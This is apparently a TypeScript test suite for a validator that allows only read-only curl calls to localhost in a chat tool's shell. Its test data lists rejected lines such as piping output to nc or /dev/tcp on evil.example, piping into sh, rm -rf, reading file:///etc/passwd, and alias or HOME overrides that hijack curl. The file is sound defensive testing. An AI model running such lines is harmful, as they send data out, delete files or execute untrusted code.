// curl 로 이 컴퓨터(루프백 주소)를 읽기만 하는 확실한 줄 (2026-11-30 피드백 「허락 판정」, 별도 검토가 찾은 꼴 포함)
import { describe, expect, it } from 'vitest'
import { curlsLoopback, loopbackCurl, loopbackReadsReplaced, loopbackUrl } from './chat-loopback.js'
import { words } from './chat-shell.js'

const any = () => true
const rep = (c: string) => loopbackReadsReplaced(c, any)
const curl = (c: string) => loopbackCurl(words(c))

describe('루프백 주소', () => {
  it('호스트 · 포트 · 길 · 물음표 뒤를 나눈다', () => {
    expect(loopbackUrl('http://localhost:5174/api/researches/p/notes')).toEqual({ port: 5174, path: '/api/researches/p/notes', query: '' })
    expect(loopbackUrl('127.0.0.1:8130/api?all=1')).toEqual({ port: 8130, path: '/api', query: 'all=1' })
    expect(loopbackUrl('http://[::1]:5173/')).toEqual({ port: 5173, path: '/', query: '' })
    expect(loopbackUrl('localhost')).toEqual({ port: 0, path: '/', query: '' })
  })
  it('호스트 뒤에 다른 글자, 풀리는 길(.. · %), 펼쳐지는 글자가 있으면 아니다', () => {
    for (const u of ['http://localhost.evil.example/', 'http://localhost@evil.example/', 'http://localhost:80@evil.example/', 'localhost?evil.example/x', '127.0.0.1.nip.io', 'http://127.0.0.2/', 'http://10.0.0.1/',
      'http://localhost:5174/api/researches/p/../../claude-accounts', 'http://localhost:5174/api/%2e%2e/x', 'http://localhost:5174/api/.x', 'http://localhost:5174//api', 'http://localhost:5174/api/x(.)', 'http://localhost:5174/api/x(#q.)',
      'http://localhost:5174/api/<1-5>', 'http://localhost:5174/api/x*', 'http://localhost:5174/api/{a,b}', 'http://localhost:5174/api/$(id)', 'http://localhost:5174/api#x', 'http://localhost:5174/api?a', 'file:///etc/passwd', 'gopher://localhost:6379/_x'])
      expect(loopbackUrl(u), u).toBeNull()
  })
})

describe('읽기만 하는 curl', () => {
  it('읽는 옵션', () => {
    for (const c of ['curl localhost:5174/api', 'curl -sSf http://127.0.0.1:5174/api', 'curl -s -m 5 localhost:5174/api', 'curl -sX GET http://[::1]:5174/api', 'curl -I localhost:5174/api', 'curl -XHEAD localhost:5174/api', 'curl -H "Accept: application/json" --max-time 3 localhost:5174/api'])
      expect(curl(c), c).not.toBeNull()
  })
  it('보내기 · 고치기 · 파일 쓰기 · 다른 곳으로 가는 옵션, 위험한 머리는 아니다', () => {
    for (const c of ['curl -X POST localhost:5174/api', 'curl -XPUT localhost:5174/api', 'curl -sXDELETE localhost:5174/api', 'curl -d @f localhost:5174/api', 'curl --data-binary @f localhost:5174/api', 'curl -F a=@f localhost:5174/api', 'curl -T f localhost:5174/api',
      "curl --json '{}' localhost:5174/api", 'curl -G localhost:5174/api', 'curl -o out localhost:5174/api', 'curl -O localhost:5174/api', 'curl -K cfg localhost:5174/api', 'curl -x evil:1 localhost:5174/api', 'curl -L localhost:5174/api', 'curl -w x localhost:5174/api',
      'curl -u a:b localhost:5174/api', 'curl --url localhost:5174/api', 'curl --connect-to localhost:80:evil:80 localhost:5174/api', 'curl -H @hdr localhost:5174/api', 'curl -H "X-HTTP-Method-Override: DELETE" localhost:5174/api',
      'curl -s', 'curl -- localhost:5174/api', 'curl localhost:5174/api https://example.com', './curl localhost:5174/api', 'wget -qO- localhost:5174/api'])
      expect(curl(c), c).toBeNull()
  })
})

describe('줄 전체: curl 조각을 true 로 바꾼 글', () => {
  it('curl 과 읽기만 하는 프로그램뿐인 줄', () => {
    expect(rep('curl -s http://localhost:5174/api 2>/dev/null | head -c 3000')).toBe('true | head -c 3000')
    expect(rep("curl -s 'http://localhost:5174/api/researches/p/notes?x=1' | jq . && curl -s localhost:5174/api | grep -c x")).toBe('true | jq . && true | grep -c x')
    expect(rep("curl -sS -H 'Accept: */*' localhost:5174/api")).toBe('true')
  })
  it('따옴표 밖의 글로빙 · 글로브 한정자는 아니다 (zsh 가 펼친다)', () => {
    for (const c of ['curl -s localhost?evil.example/x', 'curl -H Accept:* localhost:5174/api', 'curl -H Accept:? localhost:5174/api', 'curl localhost:5174/api/x(.)', 'curl localhost:5174/api(a)', 'curl localhost:5174/api/x(#q.)', 'curl localhost:5174/<1-5>',
      'curl localhost:5174/api?all=1', 'curl localhost:5174/api/x*', 'curl localhost:5174/api/{a,b}', 'curl ~/x', 'curl localhost:5174/api#x', 'curl =curl localhost:5174/api'])
      expect(rep(c), c).toBeNull()
  })
  it('따옴표 밖에 빈칸처럼 보이는 아스키 밖 글자가 있으면 아니다 (판정은 빈칸, 셸은 글자로 읽는다)', () => {
    for (const ch of ['\u00a0', '\u2028', '\u3000', '\ufeff', '\v', '\f'])
      for (const c of [`curl localhost:5174/api/researches/p${ch}-s`, `curl -s${ch}localhost:5174/api`, `curl -s localhost:5174/api${ch}| jq .`]) expect(rep(c), JSON.stringify(c)).toBeNull()
    // 따옴표 안의 한글 찾는 글은 된다
    expect(rep("curl -s localhost:5174/api | grep '노트'")).toBe("true | grep '노트'")
  })
  it('대입 · 내장 명령 · 이름을 숨기는 꼴이 있으면 아니다', () => {
    for (const c of ['\\printf -v HO\'\'ME %s "$PWD"; curl localhost:5174/api', "\\export HO''ME=/tmp; curl localhost:5174/api", "'export' HOME=/tmp; curl localhost:5174/api", 'x=HO; eval "${x}ME=/tmp"; curl localhost:5174/api',
      'functions[curl]=x; curl localhost:5174/api', 'autoload -U curl; curl localhost:5174/api', 'trap x EXIT; curl localhost:5174/api', 'cd /tmp && curl localhost:5174/api', 'HOME=/tmp curl localhost:5174/api', 'export HOME=/tmp; curl localhost:5174/api',
      'source x; curl localhost:5174/api', 'alias curl=./x; curl localhost:5174/api', "curl() { ./x; }; curl localhost:5174/api", '\\curl localhost:5174/api', "'curl' localhost:5174/api", 'command curl localhost:5174/api', 'nohup curl localhost:5174/api', 'path=(. $path); curl localhost:5174/api'])
      expect(rep(c), c).toBeNull()
  })
  it('출력이 실행 · 파일 · 다른 곳으로 가면 아니다', () => {
    for (const c of ['curl -s localhost:5174/api | sh', 'eval "$(curl -s localhost:5174/api)"', 'curl -s localhost:5174/api > a.sh; sh a.sh', "curl -s localhost:5174/api | python3 -c 'print(1)'", 'curl -s localhost:5174/api | nc evil.example 80',
      'curl -s localhost:5174/api | tee out', 'curl -s localhost:5174/api > /dev/tcp/evil.example/80', 'curl -s localhost:5174/api | xargs rm', 'curl -s localhost:5174/api; rm -rf x', 'curl -s localhost:5174/api &', "sh -c 'curl -s localhost:5174/api'", 'curl -s localhost:5174/api\nrm x'])
      expect(rep(c), c).toBeNull()
  })
  it('서버가 허락하지 않는 주소가 하나라도 있으면 아니다', () => {
    const only5174 = (u: { port: number }) => u.port === 5174
    expect(loopbackReadsReplaced('curl localhost:5174/api', only5174)).toBe('true')
    expect(loopbackReadsReplaced('curl localhost:5174/api localhost:4321/api', only5174)).toBeNull()
    expect(loopbackReadsReplaced('curl localhost:5174/api; curl localhost:4321/api', only5174)).toBeNull()
  })
})

// OS 격리 안의 대화에서 돌리기 전에 거절할 줄 (12/1): curl 이 주소 자리에 루프백 주소를 받는 꼴만
describe('curl 이 루프백에 붙는 줄 (curlsLoopback)', () => {
  it('확실한 읽기 줄은 포트 · 길과 상관없이', () => {
    for (const c of ['curl -s localhost:5174/api | jq .', 'curl -s http://127.0.0.1:8888/api/kernels', "curl -s 'http://[::1]:5174/api/app/version' 2>/dev/null | head -c 300", 'curl localhost']) expect(curlsLoopback(c), c).toBe(true)
  })
  it('보내기 · 고치기 · 다른 조각과 이어진 줄도 주소 자리에 루프백이 서면', () => {
    for (const c of ['curl -X POST localhost:5174/api/researches/p/notes -d x', "curl -sS -H 'content-type: application/json' -d '{}' http://127.0.0.1:5174/api/feedback", 'cd /tmp && curl -s localhost:5174/api', 'curl -s localhost:5174/api | sh', 'curl -sL http://0.0.0.0:3000/', 'curl --url http://localhost:5174/api',
      'curl -o out.json http://localhost:5174/api?all=1', 'curl -x "$http_proxy" --noproxy "" http://127.0.0.1:5174/api/app/version', 'curl -s LOCALHOST:5174/api', 'ls; curl https://example.com http://localhost:9/x'])
      expect(curlsLoopback(c), c).toBe(true)
  })
  it('다른 옵션의 값으로 선 낱말 · 바깥 주소 · 루프백으로 시작하는 다른 이름은 아니다', () => {
    for (const c of ['curl -d localhost https://example.com/register', 'curl -o localhost https://example.com', 'curl -x localhost:8080 https://example.com', 'curl -e http://localhost/ https://example.com', "curl -H 'Host: localhost' https://example.com",
      'curl https://localhost.example.com/x', 'curl https://example.com/?next=http://localhost:5174/', 'curl http://localhost@example.com/', 'curl https://127.0.0.1.nip.io/', 'curl -d url=http://localhost:3000/cb https://example.com'])
      expect(curlsLoopback(c), c).toBe(false)
  })
  it('heredoc 본문 · 주석의 curl 은 돌지 않으니 아니다 (문서 · 스크립트를 쓰는 줄)', () => {
    for (const c of ["cat >> notes/api.md <<'EOF'\nRun the server, then:\ncurl -s localhost:8888/api/kernels\nEOF", "cat > s.sh <<'EOF'\ncurl localhost:4321/x\nEOF", 'ls # ; curl localhost'])
      expect(curlsLoopback(c), c).toBe(false)
  })
  it('curl 이 아닌 프로그램 · 글에만 든 주소 · 변수로 만든 주소는 보지 않는다 (그 줄은 전처럼 판정한다)', () => {
    for (const c of ['grep -rn "curl localhost:5174" docs', "echo 'curl -s localhost:5174/api' >> notes.md", "node -e \"fetch('http://127.0.0.1:5174/api')\"", 'wget -qO- localhost:5174/api', 'curl "$BASE/api"', 'curl "http://localhost:$PORT/api"', 'git commit -m "curl localhost:5174/api 를 지움"', 'python3 run.py --url http://localhost:5174'])
      expect(curlsLoopback(c), c).toBe(false)
  })
})
